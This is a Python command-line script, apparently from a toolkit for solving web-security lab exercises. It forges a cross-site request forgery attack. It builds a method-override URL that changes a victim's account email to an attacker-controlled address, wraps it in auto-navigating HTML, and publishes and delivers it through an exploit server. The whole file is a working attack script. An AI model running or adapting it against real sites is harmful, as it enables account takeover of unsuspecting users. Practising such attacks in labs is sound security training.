#!/usr/bin/env python3
import argparse

from .. import exploit_server
from ..client import base_parser, kv, origin
from . import vectors


def main() -> None:
    ap = argparse.ArgumentParser(parents=[base_parser()])
    ap.add_argument("exploit", help="exploit server URL")
    ap.add_argument("--action", default="/my-account/change-email", help="forged request path")
    ap.add_argument("--field", action="append", metavar="KEY=VALUE", help="forged field, repeatable (default email=attacker@evil-user.net)")
    ap.add_argument("--no-deliver", action="store_true")
    args = ap.parse_args()
    lab = origin(args.url)
    target = vectors.method_override_url(lab, args.action, kv(args.field or ["email=attacker@evil-user.net"]))
    body = vectors.nav_html(target)
    url = exploit_server.publish(origin(args.exploit), body, deliver=not args.no_deliver)
    print(url)
    print(body)


if __name__ == "__main__":
    main()
